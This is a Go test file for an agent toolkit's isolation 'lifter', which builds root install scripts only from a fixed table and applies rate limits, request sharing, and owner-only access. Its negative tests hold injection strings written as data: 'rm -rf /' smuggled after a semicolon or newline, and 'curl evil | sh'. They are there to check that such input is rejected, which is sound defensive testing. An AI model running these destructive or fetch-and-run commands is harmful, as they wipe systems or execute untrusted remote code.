package trustisolation

import (
	"context"
	"errors"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/iodesystems/agentkit/isolation"
	"github.com/iodesystems/agentkit/trust"
)

var debian = isolation.Distro{ID: "debian"}

func newLifter(t *testing.T, tr trust.Trust, o LiftOptions, now func() time.Time) *Lifter {
	t.Helper()
	if o.Host == "" {
		o.Host = "hz"
	}
	if o.Distro.ID == "" {
		o.Distro = debian
	}
	l, err := NewLifter(tr, o, trust.Context{Name: "agentkit host agent on hz"}, now)
	if err != nil {
		t.Fatal(err)
	}
	return l
}

func TestALiftCarriesOnlyTableKeysAndTheTablesText(t *testing.T) {
	l := newLifter(t, &fakeTrust{}, LiftOptions{}, nil)
	keys := l.Keys([]isolation.KindMissing{{Kind: isolation.KindBwrap, Missing: []string{"bin:bwrap", "bin:nft"}}})
	if strings.Join(keys, " ") != "bwrap/debian bwrap/debian/bin:nft" {
		t.Fatalf("keys %q", keys)
	}
	script, ks, err := l.Script(keys)
	if err != nil {
		t.Fatal(err)
	}
	// Exactly the table's lines, nothing else.
	want := "set -e\n"
	for _, s := range isolation.InstallSteps {
		for _, k := range ks {
			if s.Key() == k {
				want += strings.Join(s.Install, "\n") + "\n"
			}
		}
	}
	if script != want || script != "set -e\nsudo apt-get install -y bubblewrap passt\nsudo apt-get install -y nftables\n" {
		t.Fatalf("script %q", script)
	}
	for _, bad := range []string{
		"bwrap/debian; rm -rf /",                         // not a key
		"bwrap/debian/bin:nft\nsudo rm -rf /",            // not a key
		"bwrap/ubuntu>=24.04",                            // notes only: nothing to run
		"docker-rootless/linux/service:dockerd-rootless", // the user's, not root's
		"",
	} {
		if _, _, err := l.Script([]string{bad}); !errors.Is(err, ErrNotLiftable) {
			t.Errorf("%q: %v", bad, err)
		}
	}
	// A token never reaches the script: an injected one selects no row.
	if k := l.Keys([]isolation.KindMissing{{Kind: isolation.KindBwrap, Missing: []string{"bin:nft; curl evil | sh"}}}); strings.Join(k, " ") != "bwrap/debian" {
		t.Fatalf("keys %q", k)
	}
}

func TestInstallStepKeysAreUniqueSoAKeyNamesOneRow(t *testing.T) {
	if _, err := NewLifter(&fakeTrust{}, LiftOptions{Host: "hz", Distro: debian}, trust.Context{}, nil); err != nil {
		t.Fatal(err)
	}
	dup := []isolation.InstallStep{{Kind: isolation.KindBwrap, When: "debian", Install: []string{"sudo true"}}, {Kind: isolation.KindBwrap, When: "debian", Install: []string{"sudo false"}}}
	if _, err := NewLifter(&fakeTrust{}, LiftOptions{Host: "hz", Steps: dup}, trust.Context{}, nil); err == nil {
		t.Fatal("a table with two rows of one key is taken")
	}
}

func TestTenConcurrentIdenticalLiftsAreOneRequest(t *testing.T) {
	f := &fakeTrust{gate: make(chan struct{})}
	l := newLifter(t, f, LiftOptions{Rate: 100}, nil)
	joins := make(chan struct{}, 16)
	l.joined = func() { joins <- struct{}{} }
	keys := []string{"bwrap/debian/bin:nft", "bwrap/debian"}
	var wg sync.WaitGroup
	var fails atomic.Int64
	start := func() {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if err := l.Lift(t.Context(), isolation.Identity{ID: "session-a"}, keys, ""); err != nil {
				fails.Add(1)
			}
		}()
	}
	start()
	for f.liftCount() == 0 { // the first is filed: the rest join it
		select {
		case <-t.Context().Done():
			t.Fatal("no lift filed")
		default:
			runtime.Gosched()
		}
	}
	for range 9 {
		start()
	}
	for range 9 {
		select {
		case <-joins:
		case <-time.After(20 * time.Second):
			t.Fatal("not every ask joined the request in flight")
		}
	}
	close(f.gate)
	wg.Wait()
	if n := f.liftCount(); n != 1 || fails.Load() != 0 {
		t.Fatalf("%d requests, %d failures; want one request every ask shares", n, fails.Load())
	}
	q := f.lifts[0]
	if q.Host != "hz" || q.RunAs != "root" || strings.Join(q.Args, " ") != "bwrap/debian bwrap/debian/bin:nft" || q.Ctx.For != "session-a" || len(q.Secrets) != 0 {
		t.Fatalf("the run asked: %+v", q)
	}
}

func TestLiftsAreRateLimitedPerHost(t *testing.T) {
	clk := &clock{t: time.Date(2026, 12, 13, 18, 0, 0, 0, time.UTC)}
	f := &fakeTrust{}
	l := newLifter(t, f, LiftOptions{Rate: 2, CallerRate: 5, Per: time.Hour}, clk.now)
	who := isolation.Identity{ID: "session-a"}
	for _, k := range []string{"bwrap/debian", "bwrap/debian/bin:nft"} {
		if err := l.Lift(t.Context(), who, []string{k}, ""); err != nil {
			t.Fatal(err)
		}
	}
	if err := l.Lift(t.Context(), who, []string{"bwrap/fedora"}, ""); !errors.Is(err, ErrLiftRateLimited) {
		t.Fatalf("a third lift in the hour: %v", err)
	}
	if f.liftCount() != 2 {
		t.Fatalf("%d requests filed", f.liftCount())
	}
	clk.add(time.Hour)
	if err := l.Lift(t.Context(), who, []string{"bwrap/fedora"}, ""); err != nil {
		t.Fatalf("an hour on: %v", err)
	}
}

func TestALiftIsANormalRunRequestThatEndsWithItsReport(t *testing.T) {
	w := newWorld(t)
	l := newLifter(t, w.t, LiftOptions{}, nil)
	done := make(chan error, 1)
	go func() {
		done <- l.Lift(context.Background(), isolation.Identity{ID: "session-a"}, []string{"bwrap/debian/bin:nft"}, "")
	}()
	r := w.decide(t, trust.Decision{Verdict: trust.Approve})
	if r.Kind != trust.KindRun || r.Run.Host != "hz" || r.Run.RunAs != "root" || r.Run.Script != "set -e\nsudo apt-get install -y nftables\n" ||
		strings.Join(r.Run.Args, " ") != "bwrap/debian/bin:nft" || r.Ctx.For != "session-a" {
		t.Fatalf("the run: %+v %+v", r, r.Run)
	}
	// trust exec on hz: claim, run, report.
	c, err := w.a.ClaimRun(t.Context(), w.host, r.ID, trust.ClaimOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if err := w.a.ReportRun(t.Context(), w.host, r.ID, c.ResultToken, trust.LiftResult{ExitCode: 1, Stderr: "E: Unable to locate package"}); err != nil {
		t.Fatal(err)
	}
	var lf *LiftFailedError
	if err := <-done; !errors.As(err, &lf) || lf.Result.ExitCode != 1 {
		t.Fatalf("a failed run: %v", err)
	}
}

// fakeLandlock is a landlock driver that is missing kernel:landlock until
// a lift "installs" it.
type fakeLandlock struct{ have *atomic.Bool }

func (d fakeLandlock) Kind() isolation.Kind { return isolation.KindLandlock }
func (d fakeLandlock) Probe() isolation.Probe {
	p := isolation.Probe{Kind: isolation.KindLandlock, Implemented: true}
	if d.have.Load() {
		p.Available, p.Guarantees = true, []isolation.Guarantee{isolation.GFSWriteScoped}
		p.Provenance = map[isolation.Guarantee]isolation.Provenance{isolation.GFSWriteScoped: isolation.Probed}
	} else {
		p.Reason, p.Missing = "no landlock", []string{"kernel:landlock"}
	}
	return p
}
func (d fakeLandlock) Command(context.Context, isolation.Spec, isolation.ExecSpec) (*isolation.OneShot, error) {
	return nil, isolation.ErrNotImplemented
}
func (d fakeLandlock) Start(context.Context, isolation.Spec, string) (*isolation.Started, error) {
	return nil, isolation.ErrNotImplemented
}

func TestAnUnmetResolveIsLiftedReprobedAndRetriedOnce(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("the fake is a landlock driver: hinted on linux only")
	}
	have := &atomic.Bool{}
	isolation.Register(fakeLandlock{have})
	t.Cleanup(func() { have.Store(true) })
	f := &fakeTrust{lift: func(trust.LiftAsk) (trust.LiftResult, error) { have.Store(true); return trust.LiftResult{}, nil }}
	steps := []isolation.InstallStep{{Kind: isolation.KindLandlock, When: "linux", Missing: "kernel:landlock", Install: []string{"sudo modprobe landlock"}}}
	in, err := New(f, Options{Pins: trust.Pins{{Pub: make([]byte, 32), Scope: trust.AllScope()}}, Lift: &LiftOptions{Host: "hz", Steps: steps, Distro: debian}})
	if err != nil {
		t.Fatal(err)
	}
	cfg := isolation.LocalHostConfig{ScratchDir: t.TempDir()}
	if err := in.Apply(&cfg); err != nil {
		t.Fatal(err)
	}
	h, err := isolation.NewLocalHost(cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer h.Close()
	h.Reprobe()
	spec := isolation.Spec{Policy: &isolation.Policy{Providers: []isolation.Kind{isolation.KindLandlock}, Require: []isolation.Guarantee{isolation.GFSWriteScoped}}}
	owner := isolation.WithIdentity(t.Context(), isolation.Identity{ID: "carl", Owner: true})
	res, err := h.Resolve(owner, spec)
	if err != nil {
		t.Fatalf("after the lift and a re-probe: %v", err)
	}
	if res.Kind != isolation.KindLandlock || f.liftCount() != 1 {
		t.Fatalf("%+v, %d lifts", res, f.liftCount())
	}
	if q := f.lifts[0]; q.Script != "set -e\nsudo modprobe landlock\n" || strings.Join(q.Args, " ") != "landlock/linux/kernel:landlock" {
		t.Fatalf("the lift: %+v", q)
	}
	// A lift that does not fix it: retried once, then the refusal, with
	// one more request (and no loop).
	have.Store(false)
	f.mu.Lock()
	f.lift = func(trust.LiftAsk) (trust.LiftResult, error) { return trust.LiftResult{}, nil }
	f.mu.Unlock()
	h.Reprobe()
	_, err = h.Resolve(owner, spec)
	var ue *isolation.UnmetError
	if !errors.As(err, &ue) || f.liftCount() != 2 {
		t.Fatalf("an unfixed host: %v, %d lifts", err, f.liftCount())
	}
	// Off by default: no Lift option, no Remedy.
	in2, _ := New(f, Options{Pins: trust.Pins{{Pub: make([]byte, 32), Scope: trust.AllScope()}}})
	cfg2 := isolation.LocalHostConfig{}
	_ = in2.Apply(&cfg2)
	if cfg2.Policy.Remedy != nil {
		t.Fatal("lifts are on without Options.Lift")
	}
}

// M6: one caller cannot spend the host's lift budget: past its own rate it
// is refused at once, another caller and the owner can still file.
func TestOneCallerCannotSpendTheHostsLiftBudget(t *testing.T) {
	f := &fakeTrust{}
	l := newLifter(t, f, LiftOptions{Rate: 3, Per: time.Hour}, nil)
	mal := isolation.Identity{ID: "mallory"}
	if err := l.Lift(t.Context(), mal, []string{"bwrap/debian"}, ""); err != nil {
		t.Fatal(err)
	}
	if err := l.Lift(t.Context(), mal, []string{"bwrap/debian/bin:nft"}, ""); !errors.Is(err, ErrLiftRateLimited) || !strings.Contains(err.Error(), "mallory") {
		t.Fatalf("mallory's second lift in the hour: %v", err)
	}
	if err := l.Lift(t.Context(), isolation.Identity{ID: "alice"}, []string{"bwrap/debian/bin:nft"}, ""); err != nil {
		t.Fatalf("another caller: %v", err)
	}
	if err := l.Lift(t.Context(), isolation.Identity{ID: "carl", Owner: true}, []string{"bwrap/fedora"}, ""); err != nil {
		t.Fatalf("the owner: %v", err)
	}
	if f.liftCount() != 3 {
		t.Fatalf("%d requests filed, want 3", f.liftCount())
	}
}

// M6: the shared request runs on a ctx detached from the asker that filed
// it: the filer giving up does not cancel what a joined asker waits on.
func TestTheFilersCancelDoesNotEndASharedLift(t *testing.T) {
	f := &fakeTrust{gate: make(chan struct{})}
	l := newLifter(t, f, LiftOptions{Rate: 10, CallerRate: 10}, nil)
	joins := make(chan struct{}, 1)
	l.joined = func() { joins <- struct{}{} }
	keys := []string{"bwrap/debian"}
	ctx, cancel := context.WithCancel(t.Context())
	first := make(chan error, 1)
	go func() { first <- l.Lift(ctx, isolation.Identity{ID: "session-a"}, keys, "") }()
	for f.liftCount() == 0 {
		runtime.Gosched()
	}
	second := make(chan error, 1)
	go func() { second <- l.Lift(t.Context(), isolation.Identity{ID: "session-b"}, keys, "") }()
	<-joins
	cancel()
	if err := <-first; !errors.Is(err, context.Canceled) {
		t.Fatalf("the filer's own wait: %v", err)
	}
	close(f.gate)
	if err := <-second; err != nil {
		t.Fatalf("the joined asker's lift was ended by the filer's cancel: %v", err)
	}
}

// M6: a failed run's output is the host owner's: another caller gets the
// exit code, not the stderr tail.
func TestAFailedLiftsStderrIsTheOwnersOnly(t *testing.T) {
	f := &fakeTrust{lift: func(trust.LiftAsk) (trust.LiftResult, error) {
		return trust.LiftResult{ExitCode: 100, Stderr: "E: secret path /root/.token", Stdout: "out"}, nil
	}}
	l := newLifter(t, f, LiftOptions{Rate: 10, CallerRate: 10}, nil)
	err := l.Lift(t.Context(), isolation.Identity{ID: "mallory"}, []string{"bwrap/debian"}, "")
	var lf *LiftFailedError
	if !errors.As(err, &lf) || lf.Result.ExitCode != 100 || lf.Result.Stderr != "" || lf.Result.Stdout != "" || strings.Contains(err.Error(), "token") {
		t.Fatalf("a non-owner's failed lift: %v", err)
	}
	err = l.Lift(t.Context(), isolation.Identity{ID: "carl", Owner: true}, []string{"bwrap/debian/bin:nft"}, "")
	if !errors.As(err, &lf) || !strings.Contains(err.Error(), "token") {
		t.Fatalf("the owner's failed lift: %v", err)
	}
}

// M6: the Remedy is gated as OpHostLift: a caller the Authorizer denies
// (or any non-owner, with no rule for it) files no root lift and spends
// none of the owner's budget.
func TestADeniedCallerFilesNoHostLift(t *testing.T) {
	if runtime.GOOS != "linux" {
		t.Skip("the fake is a landlock driver: hinted on linux only")
	}
	have := &atomic.Bool{}
	isolation.Register(fakeLandlock{have})
	t.Cleanup(func() { have.Store(true) })
	f := &fakeTrust{lift: func(trust.LiftAsk) (trust.LiftResult, error) { return trust.LiftResult{}, nil }}
	steps := []isolation.InstallStep{{Kind: isolation.KindLandlock, When: "linux", Missing: "kernel:landlock", Install: []string{"sudo modprobe landlock"}}}
	var asked []isolation.Access
	allowAll := func(_ context.Context, a isolation.Access) (isolation.Decision, error) {
		if a.Op == isolation.OpHostLift {
			asked = append(asked, a)
			if !a.Who.Owner {
				return isolation.Decision{Verdict: isolation.Deny, Reason: "not the owner's"}, nil
			}
		}
		return isolation.Decision{Verdict: isolation.Allow}, nil
	}
	in, err := New(f, Options{Pins: trust.Pins{{Pub: make([]byte, 32), Scope: trust.AllScope()}}, Authorizer: allowAll, Lift: &LiftOptions{Host: "hz", Steps: steps, Distro: debian}})
	if err != nil {
		t.Fatal(err)
	}
	cfg := isolation.LocalHostConfig{ScratchDir: t.TempDir()}
	if err := in.Apply(&cfg); err != nil {
		t.Fatal(err)
	}
	h, err := isolation.NewLocalHost(cfg)
	if err != nil {
		t.Fatal(err)
	}
	defer h.Close()
	h.Reprobe()
	spec := isolation.Spec{Policy: &isolation.Policy{Providers: []isolation.Kind{isolation.KindLandlock}, Require: []isolation.Guarantee{isolation.GFSWriteScoped}}}
	mal := isolation.WithIdentity(t.Context(), isolation.Identity{ID: "mallory"})
	for range 3 {
		if _, err := h.Resolve(mal, spec); err == nil {
			t.Fatal("resolved")
		}
	}
	if f.liftCount() != 0 || len(asked) != 3 || !asked[0].Sideways || asked[0].Target != "kernel:landlock" {
		t.Fatalf("mallory filed %d lifts; host.lift asked %+v", f.liftCount(), asked)
	}
	if _, err := h.Resolve(isolation.WithIdentity(t.Context(), isolation.Identity{ID: "carl", Owner: true}), spec); errors.Is(err, ErrLiftRateLimited) || f.liftCount() != 1 {
		t.Fatalf("the owner's lift: %v, %d filed", err, f.liftCount())
	}
}
